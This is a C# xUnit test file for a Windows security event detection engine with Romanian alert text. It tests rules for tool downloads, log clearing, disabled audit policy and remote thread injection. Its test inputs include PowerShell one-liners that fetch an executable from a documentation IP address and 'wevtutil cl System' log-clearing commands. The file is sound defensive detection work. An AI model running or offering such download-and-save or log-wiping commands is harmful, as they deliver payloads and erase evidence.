        [InlineData("Invoke-WebRequest -Uri http://203.0.113.7/a `\r\n  -OutFile C:\\t\\a.exe", "T1105")]
        [InlineData("iwr http://203.0.113.7/a -OutFile \"C:\\Program Files\\t\\a.exe\"", "T1105")]
        [InlineData("(New-Object Net.WebClient).DownloadFile('http://203.0.113.7/a','C:\\t\\a.ps1')", "T1105")]
        [InlineData("iwr https://intranet.example.invalid/date -OutFile C:\\t\\date.csv -UserAgent inventar.ps1", null)]
        [InlineData("iwr https://intranet.example.invalid/app.map -OutFile C:\\t\\app.js.map", null)]
        [InlineData("(New-Object Net.WebClient).DownloadFile('https://intranet.example.invalid/a','C:\\t\\app.js.map')", null)]
        [InlineData("iwr https://intranet.example.invalid/a -OutFile C:\\t\\a.txt\r\n$name = 'x'; Copy-Item a -Destination C:\\t\\a.exe", null)]
        public void A_program_brought_from_the_network_is_told_by_the_file_it_is_saved_in(string text, string? technique) =>
            Assert.Equal(technique, EventRules.Judge(Script(text))?.Technique);

        [Fact]
        public void A_name_that_would_turn_the_sentence_around_is_made_visible()
        {
            var j = EventRules.Judge(AccountCreated("ana\u202Enimda", by: "ion\u202Etoor"))!;
            Assert.Contains("ana⟨U+202E⟩nimda", j.Seen);
            Assert.Contains("ion⟨U+202E⟩toor", j.Seen);
            Assert.False((j.Seen + j.Plain).Contains('\u202E'));
        }

        [Fact]
        public void A_cleared_log_is_named_from_its_event_and_another_104_is_not_a_cleared_log()
        {
            var j = EventRules.Judge(LogCleared(104, "Windows PowerShell"))!;
            Assert.Equal(("Medium", "T1070.001"), (j.Severity, j.Technique));
            Assert.Contains("(Windows PowerShell)", j.Seen);
            Assert.Contains(@"din contul „LAB\ana”", j.Seen);
            Assert.Contains("(Security)", EventRules.Judge(LogCleared(1102, ""))!.Seen);
            Assert.Null(EventRules.Judge(Event(104, "ESENT", "Application", "svchost (4) The database engine stopped the instance (0).", Data(("Data", "svchost")))));

            var policy = new LogMaintenancePolicy([@"LAB\ana"], [new MaintenanceWindow(T0.AddHours(-1), T0.AddHours(1))]);
            var planned = EventRules.Judge(LogCleared(1102, ""), policy)!;
            Assert.Equal("Info", planned.Severity);
            Assert.Contains("planificat", planned.Title);
            Assert.Equal("Info", EventRules.Judge(Started(Sys32 + "wevtutil.exe", "wevtutil cl System"), policy)!.Severity);
            Assert.Equal("High", EventRules.Judge(Started(Sys32 + "wevtutil.exe", "wevtutil cl System", user: "altul"), policy)!.Severity);
        }

        /// <summary>T14-4: „Ridicată” in „Conturi locale și USB” and missing from the alerts. The step before hiding the traces has the same severity in both places.</summary>
        [Fact]
        public void Auditing_switched_off_by_a_person_is_an_alert_with_the_severity_of_the_page()
        {
            ParsedEvent off = AuditPolicyChanged("ana", "%%8448"), more = AuditPolicyChanged("ana", "%%8449, %%8451");
            foreach (var e in new[] { off, AuditPolicyChanged("ana", "%%8450"), MessageOnly(off) })
            {
                var j = EventRules.Judge(e)!;
                var row = Assert.Single(new StandaloneSamAuditEngine().Analyze([e]));
                Assert.Equal(("High", "T1562.002"), (j.Severity, j.Technique));
                Assert.Equal((row.FindingType, row.Severity, row.MitreTechniqueId), (j.Title, j.Severity, j.Technique));
                Assert.Contains(@"din contul „LAB\ana”", j.Seen);
                Assert.Contains("a fost oprită înregistrarea unor evenimente (categoria, cu numele din Windows: Process Creation)", j.Seen);
                Assert.Contains("Aflați cine a cerut schimbarea", AlertSteps.Of(j.Explanation));
                Assert.StartsWith("{who} a oprit înregistrarea", j.Plain);
            }

            var added = EventRules.Judge(more)!;
            Assert.Equal(("Medium", ""), (added.Severity, added.Technique));
            Assert.Contains("nu oprește înregistrarea", added.Seen);
        }

        /// <summary>Clearing the audit policy writes an event for each category: one alert with the others inside, as the page has one row.</summary>
        [Fact]
        public void Auditing_switched_off_category_by_category_is_one_live_alert()
        {
            var live = new LiveSecurityMonitoringEngine();
            var throttle = new LiveAlertThrottle();
            string[] categories = ["{0cce922b-69ae-11d9-bed3-505054503030}", "{0cce9215-69ae-11d9-bed3-505054503030}", "{0cce9216-69ae-11d9-bed3-505054503030}"];
            (DetectedIssue Alert, bool Shown) Seen(ParsedEvent e) => live.EvaluateLiveEvent(e) is { } alert ? (alert, throttle.Admit(alert, e)) : default;

            var alerts = categories.Select((c, i) => Seen(AuditPolicyChanged("ana", "%%8448", c, i))).ToList();
            Assert.Equal([true, false, false], alerts.Select(a => a.Shown));
            Assert.Equal(3, alerts[0].Alert.RelatedEvents.Count);
            Assert.Equal("High", alerts[0].Alert.Severity);
            Assert.Contains("a oprit înregistrarea unor evenimente ale Windows", alerts[0].Alert.Plain);

            Assert.True(Seen(AuditPolicyChanged("altul", "%%8448", categories[0], 3)).Shown);   // another person is another alert
            Assert.True(Seen(AuditPolicyChanged("ana", "%%8449", categories[0], 4)).Shown);      // and so is a change that stops nothing
            Assert.Null(Seen(AuditPolicyChanged("LAB-PC$", "%%8449", categories[0], 5)).Alert);
        }

        [Fact]
        public void The_audit_policy_set_by_Windows_raises_no_alert_and_planned_work_is_information()
        {
            // the group policy, applied again and again by the computer itself
            Assert.Null(EventRules.Judge(AuditPolicyChanged("LAB-PC$", "%%8449")));
            Assert.Null(EventRules.Judge(AuditPolicyChanged("SYSTEM", "%%8448, %%8451")));
            Assert.Null(EventRules.Judge(Event(4719, "AltProgram", "Application", "4719 of another program", Data(("Data", "x")))));
            // a person's account can have a name like that of a computer: its identifier says that it is none
            foreach (var name in new[] { "ana$", "LAB-PC$" })
            {
                var hidden = AuditPolicyChanged("ana", "%%8448");
                hidden.XmlData = hidden.XmlData!.Replace(">ana<", $">{name}<", StringComparison.Ordinal);
                Assert.Equal(("High", "T1562.002"), EventRules.Judge(hidden) is { } alert ? (alert.Severity, alert.Technique) : ("no alert", ""));
            }

            // exported as text, without the column of the computer or from a station renamed since: the name of the account decides, and nothing speaks of a profile that is not there (R20B-3)
            foreach (var computer in new[] { "necunoscută", "", "ALT-PC", "LAB-PC" })
                foreach (var name in new[] { "LAB-PC$", "SYSTEM" })
                {
                    var exported = MessageOnly(AuditPolicyChanged(name, "%%8448"));
                    exported.MachineName = computer;
                    Assert.Null(EventRules.Judge(exported));
                    var row = Assert.Single(new StandaloneSamAuditEngine().Analyze([exported]));
                    Assert.Equal("Info", row.Severity);
                    Assert.Contains("făcută de Windows însuși", row.Description);
                    Assert.DoesNotContain("profil", row.Description);
                }
            // the same text with the identifier of a person under such a name is a finding, in the alerts and on the page
            foreach (var name in new[] { "ana$", "SYSTEM" })
            {
                var hidden = MessageOnly(AuditPolicyChanged("ana", "%%8448"));
                hidden.Message = hidden.Message.Replace(@"LAB\ana", "S-1-5-21-1-2-3-1104", StringComparison.Ordinal).Replace("Account Name:\t\tana", "Account Name:\t\t" + name, StringComparison.Ordinal);
                Assert.Equal("High", EventRules.Judge(hidden)?.Severity);
                var row = Assert.Single(new StandaloneSamAuditEngine().Analyze([hidden]));
                Assert.Equal("High", row.Severity);
                Assert.DoesNotContain("Windows însuși", row.Description);
            }

            var policy = new LogMaintenancePolicy([@"LAB\ana"], [new MaintenanceWindow(T0.AddHours(-1), T0.AddHours(1))]);
            var planned = EventRules.Judge(AuditPolicyChanged("ana", "%%8448"), policy)!;
            Assert.Equal(("Info", ""), (planned.Severity, planned.Technique));
            Assert.Contains("planificată", planned.Caution);
            var unplanned = EventRules.Judge(AuditPolicyChanged("altul", "%%8448"), policy)!;
            Assert.Equal("High", unplanned.Severity);
            Assert.Contains("nu se potrivește cu profilul de mentenanță", unplanned.Caution);
        }

        [Fact]
        public void Code_started_in_another_program_outside_its_modules_is_told_only_for_a_program_from_a_user_folder()
        {
            static ParsedEvent Thread(string source, string module) => Event(8, Sysmon, "Microsoft-Windows-Sysmon/Operational", "CreateRemoteThread detected:",
                Data(("SourceImage", source), ("TargetImage", @"C:\Windows\System32\svchost.exe"), ("StartAddress", "0x1"), ("StartModule", module), ("StartFunction", "-")));
            Assert.Equal(("Medium", "T1055"), EventRules.Judge(Thread(@"C:\Users\Public\a.exe", "-")) is { } j ? (j.Severity, j.Technique) : default);
            Assert.Null(EventRules.Judge(Thread(@"C:\Users\Public\a.exe", @"C:\Windows\System32\kernel32.dll")));
            Assert.Null(EventRules.Judge(Thread(@"C:\Windows\System32\csrss.exe", "-")));
        }
    }

    /// <summary>Tests with a time limit run after all the others and one at a time: the time is of the rules, not of what else the machine does. The limits stay.</summary>
    [CollectionDefinition(Name, DisableParallelization = true)]
    public sealed class TimedAloneCollection { public const string Name = "timed-alone"; }
}
